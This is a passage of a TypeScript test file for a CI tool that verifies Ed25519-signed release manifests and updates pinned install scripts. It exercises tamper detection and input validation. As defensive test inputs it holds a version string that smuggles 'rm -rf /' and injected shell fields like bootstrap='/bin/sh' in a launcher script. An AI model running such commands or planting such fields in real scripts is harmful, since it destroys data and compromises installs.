import { execFile } from "node:child_process";
import { createHash, generateKeyPairSync, sign } from "node:crypto";
import { chmodSync, readFileSync, statSync } from "node:fs";
import {
  copyFile,
  mkdir,
  mkdtemp,
  readFile,
  rm,
  writeFile,
} from "node:fs/promises";
import http from "node:http";
import os from "node:os";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { promisify } from "node:util";

import { afterEach, describe, expect, it } from "vitest";
import YAML from "yaml";

import { canonicalLfBytes, sha256Hex } from "../sync-install-stack-pin.mjs";
import {
  CANONICAL_RELEASE_BASE_URL,
  DEFAULT_KIT_PUBLIC_KEY_ID,
  DEFAULT_KIT_PUBLIC_KEY_SPKI_BASE64,
  KitManifestError,
  compareKitVersion,
  isKitCompatibilityError,
  parseArgs,
  parseEd25519SpkiBase64,
  parseLocalmodelsVersion,
  runResolve,
  verifyAndValidateLocalmodelsManifest,
  verifySignedPinManifest,
} from "./localmodels-pin-resolve.mjs";

const execFileAsync = promisify(execFile);
const REPO_ROOT = path.resolve(
  path.dirname(fileURLToPath(import.meta.url)),
  "../..",
);
const RESOLVE_SCRIPT = path.join(
  REPO_ROOT,
  "scripts",
  "ci",
  "localmodels-pin-resolve.mjs",
);
const SYNC_SCRIPT = path.join(
  REPO_ROOT,
  "scripts",
  "sync-install-stack-pin.mjs",
);

const PINNED_FILES = [
  "apps/desktop/distribution/darwin-arm64.json",
  "apps/desktop/distribution/linux-x64.json",
  "apps/desktop/distribution/win32-x64.json",
  "scripts/installs/stack.sh",
  "scripts/installs/stack.ps1",
  "scripts/install/install.sh",
  "scripts/install/install.ps1",
  "scripts/installs/README.md",
  ".agents/skills/verify-linger/features/first-run-local-model-setup.md",
  ".agents/skills/verify-linger/features/local-models-and-byok.md",
  ".agents/skills/verify-linger/models-setup.spec.ts",
] as const;

const ALL_TARGETS = [
  "darwin-arm64",
  "darwin-x64",
  "linux-arm64",
  "linux-x64",
  "win32-x64",
] as const;

const COMMITTED_STACK_SH = canonicalLfBytes(
  readFileSync(path.join(REPO_ROOT, "scripts/installs/stack.sh")),
).toString("utf8");
const COMMITTED_STACK_PS1 = canonicalLfBytes(
  readFileSync(path.join(REPO_ROOT, "scripts/installs/stack.ps1")),
).toString("utf8");

interface SyntheticReleaseOptions {
  version: string;
  channel?: "stable" | "next";
  keyId?: string;
  sourceCommit?: string;
  cliContract?: string;
  archiveLayout?: string;
  schema?: number;
  minLingerVersion?: string;
  maxLingerVersion?: string | null;
  omitLaunchers?: boolean;
  mutateManifest?: (manifest: Record<string, unknown>) => void;
  mutateRelease?: (release: Record<string, unknown>) => void;
  tamperManifestBytesAfterSign?: boolean;
  badSignature?: boolean;
  omitSignature?: boolean;
  tamperStackShDigestMismatch?: boolean;
  appendStackShBodyWithMatchingDigest?: string;
  appendStackPs1BodyWithMatchingDigest?: string;
  injectLineInStackShPinBlock?: string;
  mutateStackShText?: (text: string) => string;
  mutateStackPs1Text?: (text: string) => string;
}

interface SyntheticReleaseBundle {
  version: string;
  npmVersion: string;
  sourceCommit: string;
  keyId: string;
  publicKeys: Record<string, string>;
  manifestBytes: Buffer;
  manifestSha256: string;
  manifestSignature?: string;
  releaseJsonText: string;
  stackShBytes: Buffer;
  stackPs1Bytes: Buffer;
  stackShSha256: string;
  stackPs1Sha256: string;
  kitShaByTarget: Record<string, string>;
  manifestShaByTarget: Record<string, string>;
}

const tempDirs: string[] = [];
const servers: http.Server[] = [];

afterEach(async () => {
  for (const server of servers.splice(0)) {
    await new Promise<void>((resolve) => server.close(() => resolve()));
  }
  await Promise.all(
    tempDirs.splice(0).map((dir) => rm(dir, { recursive: true, force: true })),
  );
});

function deterministicHex(seed: string, length = 64): string {
  return createHash("sha256").update(seed).digest("hex").slice(0, length);
}

async function createTempDir(prefix = "localmodels-pin-"): Promise<string> {
  const dir = await mkdtemp(path.join(os.tmpdir(), prefix));
  tempDirs.push(dir);
  return dir;
}

async function createRepoFixture(extraTargets: string[] = []): Promise<string> {
  const root = await createTempDir("linger-pin-repo-");
  for (const rel of PINNED_FILES) {
    const src = path.join(REPO_ROOT, rel);
    const dst = path.join(root, rel);
    await mkdir(path.dirname(dst), { recursive: true });
    await copyFile(src, dst);
    if (process.platform !== "win32") {
      chmodSync(dst, statSync(src).mode & 0o777);
    }
  }
  for (const extraTarget of extraTargets) {
    const [platform, arch] = extraTarget.split("-");
    const template = JSON.parse(
      await readFile(
        path.join(REPO_ROOT, "apps/desktop/distribution/linux-x64.json"),
        "utf8",
      ),
    ) as Record<string, unknown>;
    template.platform = platform;
    template.arch = arch;
    await writeFile(
      path.join(root, `apps/desktop/distribution/${extraTarget}.json`),
      `${JSON.stringify(template, null, 2)}\n`,
      "utf8",
    );
  }
  return root;
}

async function snapshotFiles(
  root: string,
  relPaths: readonly string[],
): Promise<Record<string, Buffer>> {
  const out: Record<string, Buffer> = {};
  for (const rel of relPaths) {
    out[rel] = await readFile(path.join(root, rel));
  }
  return out;
}

function replaceBlock(
  source: string,
  beginMarker: string,
  endMarker: string,
  replacement: string,
): string {
  const pattern = new RegExp(
    `^${beginMarker}\\n[\\s\\S]*?\\n${endMarker}$`,
    "m",
  );
  if (!pattern.test(source)) {
    throw new Error(`Missing ${beginMarker}..${endMarker}`);
  }
  return source.replace(pattern, replacement);
}

function buildSyntheticRelease(
  opts: SyntheticReleaseOptions,
): SyntheticReleaseBundle {
  const { version, npmVersion, isPrerelease } = parseLocalmodelsVersion(
    opts.version,
  );
  const channel = opts.channel ?? (isPrerelease ? "next" : "stable");
  const keyId = opts.keyId ?? DEFAULT_KIT_PUBLIC_KEY_ID;
  const sourceCommit =
    opts.sourceCommit ?? deterministicHex(`commit:${version}`, 40);
  const runtimeVersions = {
    antigravity: "1.6.0",
    claude: "2.2.10",
    codex: "0.180.0",
    pi: "1.6.1",
  };
  const runtimeBaselines = {
    antigravity: "1.5.12",
    claude: "2.1.282",
    codex: "0.166.0",
    pi: "1.2.0",
  };

  const { privateKey, publicKey } = generateKeyPairSync("ed25519");
  const spkiBase64 = (
    publicKey.export({ format: "der", type: "spki" }) as Buffer
  ).toString("base64");

  const manifestKits: Record<string, Record<string, unknown>> = {};
  const releaseKits: Record<string, Record<string, unknown>> = {};
  const releaseRuntimes: Record<string, Record<string, unknown>> = {};
  const kitShaByTarget: Record<string, string> = {};
  const manifestShaByTarget: Record<string, string> = {};
  const stackShKitLines: string[] = [];
  const stackShBootstrapLines: string[] = [];
  const stackPs1KitLines: string[] = [];
  const stackPs1BootstrapLines: string[] = [];

  for (let i = 0; i < ALL_TARGETS.length; i += 1) {
    const target = ALL_TARGETS[i];
    const pythonPath =
      target === "win32-x64" ? "python/python.exe" : "python/bin/python3.12";
    const kitSha = deterministicHex(`kit:${version}:${target}`);
    const manifestSha = deterministicHex(`manifest:${version}:${target}`);
    const inventorySha = deterministicHex(`inv:${version}:${target}`);
    const kitBytes = 2_400_000 + i * 111;
    const rtPkg = `@simplexai/localmodels-python-${target}`;
    const rtName = `localmodels-python-${target}`;
    const rtVersion = `3.12.16-r20261201.h${deterministicHex(`rtver:${version}:${target}`, 12)}`;
    const rtSha = deterministicHex(`rtsha:${version}:${target}`);
    const rtManifestSha = deterministicHex(`rtman:${version}:${target}`);
    const rtInvSha = deterministicHex(`rtinv:${version}:${target}`);
    const rtSourceSha = deterministicHex(`rtsrc:${version}:${target}`);
    const rtBytes = 11_500_000 + i * 500;
    const rtCdnUrl = `${CANONICAL_RELEASE_BASE_URL}/python/${rtVersion}/${target}.tgz`;
    const rtMirrors = [
      `https://registry.npmjs.org/${rtPkg}/-/${rtName}-${rtVersion}.tgz`,
      `https://cdn.npmmirror.com/packages/${rtPkg}/${rtVersion}/${rtName}-${rtVersion}.tgz`,
    ];

    kitShaByTarget[target] = kitSha;
    manifestShaByTarget[target] = manifestSha;
    manifestKits[target] = {
      url: `${CANONICAL_RELEASE_BASE_URL}/${version}/${target}.tgz`,
      mirrors: [
        `https://registry.npmjs.org/@simplexai/localmodels-${target}/-/localmodels-${target}-${npmVersion}.tgz`,
        `https://cdn.npmmirror.com/packages/@simplexai/localmodels-${target}/${npmVersion}/localmodels-${target}-${npmVersion}.tgz`,
      ],
      sha256: kitSha,
      bytes: kitBytes,
      sourceCommit,
      manifestSha256: manifestSha,
      pythonRuntime: {
        package: rtPkg,
        version: rtVersion,
        url: rtCdnUrl,
        mirrors: rtMirrors,
        sha256: rtSha,
        bytes: rtBytes,
        manifestSha256: rtManifestSha,
        python: pythonPath,
      },
    };
    releaseKits[target] = {
      bootstrap: {
        entries: 380,
        files: 365,
        inventorySha256: inventorySha,
        moduleDir: "modules",
        python: pythonPath,
      },
      bytes: kitBytes,
      manifestSha256: manifestSha,
      pythonRuntime: {
        bytes: rtBytes,
        manifestSha256: rtManifestSha,
        package: rtPkg,
        python: pythonPath,
        sha256: rtSha,
        version: rtVersion,
      },
      sha256: kitSha,
      sourceCommit,
      url: `https://registry.npmjs.org/@simplexai/localmodels-${target}/-/localmodels-${target}-${npmVersion}.tgz`,
    };
    releaseRuntimes[target] = {
      bytes: rtBytes,
      cdnUrl: rtCdnUrl,
      manifestSha256: rtManifestSha,
      package: rtPkg,
      sha256: rtSha,
      url: rtMirrors[0],
      version: rtVersion,
    };
    if (target !== "win32-x64") {
      stackShKitLines.push(
        `STACK_KIT_${target.replaceAll("-", "_")}='${kitSha}'`,
      );
      stackShBootstrapLines.push(
        `  ${target}) manifest='${manifestSha}'; inventory='${inventorySha}'; bytes='${kitBytes}'; files='365'; entries='380'; python='${pythonPath}'; modules='modules'; rt_package='${rtPkg}'; rt_version='${rtVersion}'; rt_py_version='3.12.16'; rt_py_release='20261201'; rt_source_sha='${rtSourceSha}'; rt_kit='${rtSha}'; rt_manifest='${rtManifestSha}'; rt_inventory='${rtInvSha}'; rt_bytes='${rtBytes}'; rt_files='1020'; rt_entries='1140' ;;`,
      );
    }
    stackPs1KitLines.push(`    '${target}' = '${kitSha}'`);
    stackPs1BootstrapLines.push(
      [
        `    '${target}' = @{`,
        `        manifest = '${manifestSha}'`,
        `        inventory = '${inventorySha}'`,
        `        bytes = '${kitBytes}'`,
        `        files = '365'`,
        `        entries = '380'`,
        `        python = '${pythonPath}'`,
        `        modules = 'modules'`,
        `        rt_package = '${rtPkg}'`,
        `        rt_version = '${rtVersion}'`,
        `        rt_py_version = '3.12.16'`,
        `        rt_py_release = '20261201'`,
        `        rt_source_sha = '${rtSourceSha}'`,
        `        rt_kit = '${rtSha}'`,
        `        rt_manifest = '${rtManifestSha}'`,
        `        rt_inventory = '${rtInvSha}'`,
        `        rt_bytes = '${rtBytes}'`,
        `        rt_files = '1020'`,
        `        rt_entries = '1140'`,
        `    }`,
      ].join("\n"),
    );
  }

  const runtimesPair = Object.entries(runtimeVersions)
    .sort(([a], [b]) => a.localeCompare(b))
    .map(([k, v]) => `${k}=${v}`)
    .join(" ");
  const baselinesPair = Object.entries(runtimeBaselines)
    .sort(([a], [b]) => a.localeCompare(b))
    .map(([k, v]) => `${k}=${v}`)
    .join(" ");

  const shPinBlock = [
    "# >>> release pin",
    `STACK_VERSION='${version}'`,
    `STACK_SOURCE_COMMIT='${sourceCommit}'`,
    `STACK_NPM_VERSION='${npmVersion}'`,
    `STACK_CAPABILITIES='{"library":"2.1","speech":"1.1","tts":"1.0"}'`,
    "# shellcheck disable=SC2034",
    `STACK_RUNTIMES='${runtimesPair}'`,
    "# shellcheck disable=SC2034",
    `STACK_RUNTIME_BASELINES='${baselinesPair}'`,
    ...stackShKitLines,
    ...(opts.injectLineInStackShPinBlock
      ? [opts.injectLineInStackShPinBlock]
      : []),
    "# <<< release pin",
  ].join("\n");

  const shBootBlock = [
    "# >>> bootstrap targets",
    'case "$target" in',
    ...stackShBootstrapLines,
    "  *) die 'release lacks bootstrap pins' ;;",
    "esac",
    "# <<< bootstrap targets",
  ].join("\n");

  const ps1PinBlock = [
    "# >>> release pin",
    `$StackVersion = '${version}'`,
    `$StackSourceCommit = '${sourceCommit}'`,
    `$StackNpmVersion = '${npmVersion}'`,
    "$StackKits = @{",
    ...stackPs1KitLines,
    "}",
    "$StackBootstrap = @{",
    ...stackPs1BootstrapLines,
    "}",
    "# <<< release pin",
  ].join("\n");

  let stackShText = replaceBlock(
    COMMITTED_STACK_SH,
    "# >>> release pin",
    "# <<< release pin",
    shPinBlock,
  );
  stackShText = replaceBlock(
    stackShText,
    "# >>> bootstrap targets",
    "# <<< bootstrap targets",
    shBootBlock,
  );
  if (opts.appendStackShBodyWithMatchingDigest) {
    stackShText += `${opts.appendStackShBodyWithMatchingDigest}\n`;
  }
  if (opts.mutateStackShText) {
    stackShText = opts.mutateStackShText(stackShText);
  }

  let stackPs1Text = replaceBlock(
    COMMITTED_STACK_PS1,
    "# >>> release pin",
    "# <<< release pin",
    ps1PinBlock,
  );
  if (opts.appendStackPs1BodyWithMatchingDigest) {
    stackPs1Text += `${opts.appendStackPs1BodyWithMatchingDigest}\n`;
  }
  if (opts.mutateStackPs1Text) {
    stackPs1Text = opts.mutateStackPs1Text(stackPs1Text);
  }

  const canonicalSh = canonicalLfBytes(Buffer.from(stackShText, "utf8"));
  const canonicalPs1 = canonicalLfBytes(Buffer.from(stackPs1Text, "utf8"));
  const stackShSha256 = sha256Hex(canonicalSh);
  const stackPs1Sha256 = sha256Hex(canonicalPs1);

  const manifestObj: Record<string, unknown> = {
    schema: opts.schema ?? 2,
    keyId,
    channel,
    sequence: 1_050_000_001,
    publishedAt: "2026-12-17T12:00:00Z",
    version,
    npmVersion,
    sourceCommit,
    compatibility: {
      archiveLayout: opts.archiveLayout ?? "npm-package-v2",
      cliContract: opts.cliContract ?? "4.0",
      diskSchemas: {
        libraryJob: "localmodels.library-job/v1",
        libraryStatus: "localmodels.library-status/v1",
        runtimeIndex: "localmodels.runtime-index/v1",
        speechStatus: "localmodels.speech-status/v1",
        ttsStatus: "localmodels.tts-status/v1",
      },
      httpContracts: { speechSidecar: 1, ttsSidecar: 1 },
      kitPythonMinor: "3.12",
      maxCatalogModels: 256,
      maxLingerVersion:
        opts.maxLingerVersion !== undefined ? opts.maxLingerVersion : null,
      minDaemonVersion: "0.78.0",
      minLingerVersion: opts.minLingerVersion ?? "0.2.4",
    },
    rollout: { percent: 100, salt: version },
    runtimeVersions,
    runtimeBaselines,
    kits: manifestKits,
  };
  if (opts.mutateManifest) opts.mutateManifest(manifestObj);

  const signedManifestBytes = Buffer.from(
    `${JSON.stringify(manifestObj, null, 2)}\n`,
    "utf8",
  );
  const sigBuf = sign(null, signedManifestBytes, privateKey);
  if (opts.badSignature) sigBuf[0] ^= 0xff;
  const manifestBytes = opts.tamperManifestBytesAfterSign
    ? Buffer.concat([signedManifestBytes, Buffer.from(" ")])
    : signedManifestBytes;

  const releaseObj: Record<string, unknown> = {
    schemaVersion: 1,
    archiveLayout: "npm-package-v2",
    baseUrl: `${CANONICAL_RELEASE_BASE_URL}/${version}`,
    version,
    npmVersion,
    sourceCommit,
    runtimeVersions,
    runtimeBaselines,
    kits: releaseKits,
    runtimes: releaseRuntimes,
    ...(opts.omitLaunchers
      ? {}
      : {
          launchers: {
            "stack.sh": {
              version,
              sourceCommit,
              sha256: stackShSha256,
              bytes: canonicalSh.length,
            },
            "stack.ps1": {
              version,
              sourceCommit,
              sha256: stackPs1Sha256,
              bytes: canonicalPs1.length,
            },
          },
        }),
  };
  if (opts.mutateRelease) opts.mutateRelease(releaseObj);

  const servedStackShBytes = opts.tamperStackShDigestMismatch
    ? Buffer.concat([canonicalSh, Buffer.from("# tampered-after-digest\n")])
    : canonicalSh;

  return {
    version,
    npmVersion,
    sourceCommit,
    keyId,
    publicKeys: { [DEFAULT_KIT_PUBLIC_KEY_ID]: spkiBase64 },
    manifestBytes,
    manifestSha256: sha256Hex(manifestBytes),
    manifestSignature: opts.omitSignature
      ? undefined
      : `${sigBuf.toString("base64")}\n`,
    releaseJsonText: `${JSON.stringify(releaseObj, null, 2)}\n`,
    stackShBytes: servedStackShBytes,
    stackPs1Bytes: canonicalPs1,
    stackShSha256,
    stackPs1Sha256,
    kitShaByTarget,
    manifestShaByTarget,
  };
}

async function startFeedServer(
  bundles: Record<string, SyntheticReleaseBundle>,
): Promise<{ baseUrl: string; requests: string[] }> {
  const requests: string[] = [];
  const server = http.createServer((req, res) => {
    const reqPath = req.url ?? "/";
    requests.push(reqPath);
    const match = /^\/cli\/localmodels\/([^/]+)\/([^/]+)$/.exec(reqPath);
    if (!match) return void res.writeHead(404).end("not found");
    const [, version, fileName] = match;
    const bundle = bundles[version];
    if (!bundle) return void res.writeHead(404).end("unknown version");
    if (fileName === "manifest.json") {
      res.writeHead(200, { "content-type": "application/json" });
      return void res.end(bundle.manifestBytes);
    }
    if (fileName === "manifest.json.sig") {
      if (bundle.manifestSignature === undefined) {
        return void res.writeHead(404).end("missing signature");
      }
      res.writeHead(200, { "content-type": "text/plain" });
      return void res.end(bundle.manifestSignature);
    }
    if (fileName === "release.json") {
      res.writeHead(200, { "content-type": "application/json" });
      return void res.end(bundle.releaseJsonText);
    }
    if (fileName === "stack.sh") {
      res.writeHead(200, { "content-type": "text/plain" });
      return void res.end(bundle.stackShBytes);
    }
    if (fileName === "stack.ps1") {
      res.writeHead(200, { "content-type": "text/plain" });
      return void res.end(bundle.stackPs1Bytes);
    }
    res.writeHead(404).end("unknown file");
  });

  await new Promise<void>((resolve) =>
    server.listen(0, "127.0.0.1", () => resolve()),
  );
  servers.push(server);
  const address = server.address();
  if (!address || typeof address === "string") {
    throw new Error("Failed to bind local feed test server");
  }
  return {
    baseUrl: `http://127.0.0.1:${address.port}/cli/localmodels`,
    requests,
  };
}

function readGoMinimumRuntimeVersions(): Record<string, string> {
  const src = readFileSync(
    path.join(
      REPO_ROOT,
      "apps/computer/local-daemon/internal/provider/native/version.go",
    ),
    "utf8",
  );
  const minimums: Record<string, string> = {};
  for (const rt of ["claude", "codex", "pi"]) {
    const match = new RegExp(`"${rt}"\\s*:\\s*"([^"]+)"`).exec(src);
    if (!match?.[1]) throw new Error(`Missing ${rt} in Go MinimumVersions`);
    minimums[rt] = match[1];
  }
  return minimums;
}

describe("Shared Schema v2 vectors and Ed25519 key parity", () => {
  it("matches localmodels-active.ts, kit_manifest.go, and shared fixture keys byte-for-byte", async () => {
    const tsSource = await readFile(
      path.join(
        REPO_ROOT,
        "packages/local-installation/src/localmodels-active.ts",
      ),
      "utf8",
    );
    const goSource = await readFile(
      path.join(
        REPO_ROOT,
        "apps/computer/local-daemon/internal/localmodels/kit_manifest.go",
      ),
      "utf8",
    );
    const fixture = JSON.parse(
      await readFile(
        path.join(
          REPO_ROOT,
          "contracts/fixtures/localmodels-manifest-vectors.json",
        ),
        "utf8",
      ),
    ) as {
      productionKeyId: string;
      productionPublicKeySpkiBase64: string;
    };

    expect(tsSource).toContain(
      `DEFAULT_KIT_PUBLIC_KEY_ID = "${DEFAULT_KIT_PUBLIC_KEY_ID}"`,
    );
    expect(tsSource).toContain(`"${DEFAULT_KIT_PUBLIC_KEY_SPKI_BASE64}"`);
    expect(goSource).toContain(
      `DefaultKitPublicKeyID = "${DEFAULT_KIT_PUBLIC_KEY_ID}"`,
    );
    expect(goSource).toContain(
      `DefaultKitPublicKeySPKIBase64 = "${DEFAULT_KIT_PUBLIC_KEY_SPKI_BASE64}"`,
    );
    expect(fixture.productionKeyId).toBe(DEFAULT_KIT_PUBLIC_KEY_ID);
    expect(fixture.productionPublicKeySpkiBase64).toBe(
      DEFAULT_KIT_PUBLIC_KEY_SPKI_BASE64,
    );
  });

  it("matches every manifestCase and versionCase in contracts/fixtures/localmodels-manifest-vectors.json", async () => {
    const fixture = JSON.parse(
      await readFile(
        path.join(
          REPO_ROOT,
          "contracts/fixtures/localmodels-manifest-vectors.json",
        ),
        "utf8",
      ),
    ) as {
      keys: Record<string, string>;
      manifestCases: Array<{
        name: string;
        manifestRaw: string;
        signature: string;
        options: {
          target: string;
          lingerVersion?: string;
          daemonVersion?: string;
          maxCatalogModelsCap?: number;
          minimumRuntimeBaselines?: Record<string, string>;
        };
        expectOk: boolean;
        expectErrorCode?: string;
        expectCompatibilityError?: boolean;
        expectVersion?: string;
        expectSha256?: string;
      }>;
      versionCases: Array<{ a: string; b: string; expectCompare: number }>;
    };

    const publicKeys = Object.fromEntries(
      Object.entries(fixture.keys).map(([id, spki]) => [
        id,
        parseEd25519SpkiBase64(spki),
      ]),
    );
    const minimumRuntimeBaselines = readGoMinimumRuntimeVersions();

    for (const tc of fixture.manifestCases) {
      const opts = {
        minimumRuntimeBaselines,
        ...tc.options,
        publicKeys,
      };
      if (tc.expectOk) {
        const { manifest, kit } = verifyAndValidateLocalmodelsManifest(
          tc.manifestRaw,
          tc.signature,
          opts,
        );
        expect(manifest.version, tc.name).toBe(tc.expectVersion);
        expect(kit?.sha256, tc.name).toBe(tc.expectSha256);
      } else {
        let caught: unknown;
        try {
          verifyAndValidateLocalmodelsManifest(
            tc.manifestRaw,
            tc.signature,
            opts,
          );
        } catch (err) {
          caught = err;
        }
        expect(caught, tc.name).toBeInstanceOf(KitManifestError);
        expect((caught as KitManifestError).code, tc.name).toBe(
          tc.expectErrorCode,
        );
        expect(isKitCompatibilityError(caught), tc.name).toBe(
          tc.expectCompatibilityError,
        );
      }
    }

    for (const tc of fixture.versionCases) {
      expect(compareKitVersion(tc.a, tc.b), `${tc.a} vs ${tc.b}`).toBe(
        tc.expectCompare,
      );
    }
  });
});

describe("PEP 440 a/b/rc/dev parsing and CLI flags", () => {
  it("maps a, b, rc, and .dev identically to Go and TypeScript verifiers and rejects npm-style inputs", () => {
    expect(parseLocalmodelsVersion("0.2.5")).toEqual({
      version: "0.2.5",
      npmVersion: "0.2.5",
      isPrerelease: false,
    });
    expect(parseLocalmodelsVersion("0.2.5a1")).toEqual({
      version: "0.2.5a1",
      npmVersion: "0.2.5-a.1",
      isPrerelease: true,
    });
    expect(parseLocalmodelsVersion("0.2.5b2")).toEqual({
      version: "0.2.5b2",
      npmVersion: "0.2.5-b.2",
      isPrerelease: true,
    });
    expect(parseLocalmodelsVersion("0.2.5rc1")).toEqual({
      version: "0.2.5rc1",
      npmVersion: "0.2.5-rc.1",
      isPrerelease: true,
    });
    expect(parseLocalmodelsVersion("0.1.0.dev116")).toEqual({
      version: "0.1.0.dev116",
      npmVersion: "0.1.0-dev.116",
      isPrerelease: true,
    });

    for (const npmStyle of [
      "0.2.5-a.1",
      "0.2.5-b.2",
      "0.2.5-rc.1",
      "0.2.5-dev.1",
    ]) {
      expect(() => parseLocalmodelsVersion(npmStyle), npmStyle).toThrow(
        /PEP 440/,
      );
    }
    expect(() => parseLocalmodelsVersion("0.2.5; rm -rf /")).toThrow(
      /Invalid localmodels version/,
    );
  });

  it("validates CLI flag combinations and rejects removed/unknown flags", () => {
    const parsed = parseArgs([
      "--version",
      "0.2.5",
      "--allow-prerelease",
      "--allow-script-body-changes",
      "--dry-run",
    ]);
    expect(parsed.version).toBe("0.2.5");
    expect(parsed.allowPrerelease).toBe(true);
    expect(parsed.allowScriptBodyChanges).toBe(true);
    expect(parsed.dryRun).toBe(true);

    expect(() =>
      parseArgs(["--dry-run", "--check", "--version", "0.2.5"]),
    ).toThrow(/--dry-run cannot be combined with --check/);

    for (const removedFlag of [
      "--overlay-only",
      "--fixture-dir",
      "--base-url",
      "--manifest-only",
      "--apply-manifest",
      "--linger-version",
    ]) {
      expect(() => parseArgs([removedFlag]), removedFlag).toThrow(
        /Unknown option/,
      );
    }
  });
});

describe("Part 2A pin bump, script-body diff guard, and Linger range checks", () => {
  it("verifies Ed25519 manifest, updates all 11 files, syncs install scripts, and is idempotent", async () => {
    const root = await createRepoFixture(["linux-arm64"]);
    const release = buildSyntheticRelease({ version: "0.2.5" });
    const { baseUrl } = await startFeedServer({ "0.2.5": release });

    const allFixturePaths = [
      ...PINNED_FILES,
      "apps/desktop/distribution/linux-arm64.json",
    ];
    const before = await snapshotFiles(root, allFixturePaths);

    // Dry-run makes zero disk mutations.
    const dryRes = await runResolve(
      [
        "--version",
        "0.2.5",
        "--dry-run",
        "--feed-base-url",
        baseUrl,
        "--root",
        root,
      ],
      { publicKeys: release.publicKeys },
    );
    expect(dryRes.exitCode).toBe(0);
    expect(dryRes.summary?.changedFiles.length).toBe(allFixturePaths.length);
    const afterDry = await snapshotFiles(root, allFixturePaths);
    for (const rel of allFixturePaths) {
      expect(Buffer.compare(before[rel], afterDry[rel])).toBe(0);
    }

    // Apply full update reusing real scripts/sync-install-stack-pin.mjs.
    const writeRes = await runResolve(
      ["--version", "0.2.5", "--feed-base-url", baseUrl, "--root", root],
      { publicKeys: release.publicKeys },
    );
    expect(writeRes.exitCode).toBe(0);
    expect(writeRes.summary?.scriptBodyChangedFiles).toEqual([]);

    for (const target of [
      "darwin-arm64",
      "linux-x64",
      "win32-x64",
      "linux-arm64",
    ]) {
      const updated = JSON.parse(
        await readFile(
          path.join(root, `apps/desktop/distribution/${target}.json`),
          "utf8",
        ),
      );
      expect(updated.localmodelsTool.version).toBe("0.2.5");
      expect(updated.localmodelsTool.sha256).toBe(
        release.kitShaByTarget[target],
      );
      expect(updated.localmodelsTool.manifestSha256).toBe(
        release.manifestShaByTarget[target],
      );
      expect(updated.nativeSources.length).toBeGreaterThan(0);
    }

    const installSh = await readFile(
      path.join(root, "scripts/install/install.sh"),
      "utf8",
    );
    expect(installSh).toContain(`STACK_PIN_NPM_VERSION='0.2.5'`);
    expect(installSh).toContain(`STACK_PIN_SHA256='${release.stackShSha256}'`);

    const installPs1 = await readFile(
      path.join(root, "scripts/install/install.ps1"),
      "utf8",
    );
    expect(installPs1).toContain(`$script:StackPinNpmVersion = '0.2.5'`);
    expect(installPs1).toContain(
      `$script:StackPinSha256 = '${release.stackPs1Sha256}'`,
    );

    if (process.platform !== "win32") {
      expect(
        statSync(path.join(root, "scripts/installs/stack.sh")).mode & 0o111,
      ).not.toBe(0);
    }

    await execFileAsync(process.execPath, [
      SYNC_SCRIPT,
      "--check",
      "--root",
      root,
    ]);

    const repeatRes = await runResolve(
      ["--version", "0.2.5", "--feed-base-url", baseUrl, "--root", root],
      { publicKeys: release.publicKeys },
    );
    expect(repeatRes.exitCode).toBe(0);
    expect(repeatRes.summary?.changedFiles).toEqual([]);

    expect((await runResolve(["--check", "--root", root])).exitCode).toBe(0);
    expect(
      (
        await runResolve(
          [
            "--check",
            "--version",
            "0.2.5",
            "--feed-base-url",
            baseUrl,
            "--root",
            root,
          ],
          { publicKeys: release.publicKeys },
        )
      ).exitCode,
    ).toBe(0);
  });

  it("accepts signed PEP 440 aN and bN prereleases with --allow-prerelease and passes offline --check", async () => {
    for (const preVer of ["0.2.6a1", "0.2.6b2"]) {
      const root = await createRepoFixture();
      const release = buildSyntheticRelease({
        version: preVer,
        channel: "next",
      });
      const { baseUrl } = await startFeedServer({ [preVer]: release });

      const res = await runResolve(
        [
          "--version",
          preVer,
          "--allow-prerelease",
          "--feed-base-url",
          baseUrl,
          "--root",
          root,
        ],
        { publicKeys: release.publicKeys },
      );
      expect(res.exitCode).toBe(0);
      expect(res.summary?.npmVersion).toBe(
        parseLocalmodelsVersion(preVer).npmVersion,
      );

      const offlineCheck = await runResolve(["--check", "--root", root]);
      expect(offlineCheck.exitCode).toBe(0);
    }
  });

  it("blocks prereleases before making any HTTP requests unless --allow-prerelease is passed", async () => {
    const root = await createRepoFixture();
    const before = await snapshotFiles(root, PINNED_FILES);
    const prerelease = buildSyntheticRelease({
      version: "0.2.6rc1",
      channel: "next",
    });
    const { baseUrl, requests } = await startFeedServer({
      "0.2.6rc1": prerelease,
    });

    await expect(
      runResolve(
        ["--version", "0.2.6rc1", "--feed-base-url", baseUrl, "--root", root],
        { publicKeys: prerelease.publicKeys },
      ),
    ).rejects.toThrow(/--allow-prerelease/);
    expect(requests).toEqual([]);
    const after = await snapshotFiles(root, PINNED_FILES);
    for (const rel of PINNED_FILES) {
      expect(Buffer.compare(before[rel], after[rel])).toBe(0);
    }
  });

  it("fails closed on duplicate pins, duplicate targets/blocks, and disallowed bootstrap fields in stack.sh and stack.ps1 with zero writes", async () => {
    const cases: Array<{
      name: string;
      opts: SyntheticReleaseOptions;
      allowScriptBodyChanges?: boolean;
      errorPattern: RegExp;
    }> = [
      {
        name: "prepended duplicate darwin-arm64 case arm in stack.sh",
        opts: {
          version: "0.2.5",
          mutateStackShText: (text) =>
            text.replace(
              'case "$target" in\n',
              `case "$target" in\n  darwin-arm64) manifest='${"0".repeat(64)}'; python='python/bin/python3.12' ;;\n`,
            ),
        },
        errorPattern: /Duplicate bootstrap target "darwin-arm64"/,
      },
      {
        name: "duplicate darwin-arm64 arm still fails even with --allow-script-body-changes",
        opts: {
          version: "0.2.5",
          mutateStackShText: (text) =>
            text.replace(
              'case "$target" in\n',
              `case "$target" in\n  darwin-arm64) manifest='${"0".repeat(64)}'; python='python/bin/python3.12' ;;\n`,
            ),
        },
        allowScriptBodyChanges: true,
        errorPattern: /Duplicate bootstrap target "darwin-arm64"/,
      },
      {
        name: "non-bootstrap variable bootstrap='/bin/sh' injected in stack.sh arm",
        opts: {
          version: "0.2.5",
          mutateStackShText: (text) =>
            text.replace(
              "  darwin-arm64) ",
              "  darwin-arm64) bootstrap='/bin/sh'; ",
            ),
        },
        errorPattern: /Disallowed bootstrap field "bootstrap"/,
      },
      {
        name: "non-bootstrap variable kit='evil' injected in stack.sh arm",
        opts: {
          version: "0.2.5",
          mutateStackShText: (text) =>
            text.replace("  linux-x64) ", "  linux-x64) kit='evil'; "),
        },
        errorPattern: /Disallowed bootstrap field "kit"/,
      },
      {
        name: "non-bootstrap variable installed_only='1' injected in stack.sh arm",
        opts: {
          version: "0.2.5",
          mutateStackShText: (text) =>
            text.replace(
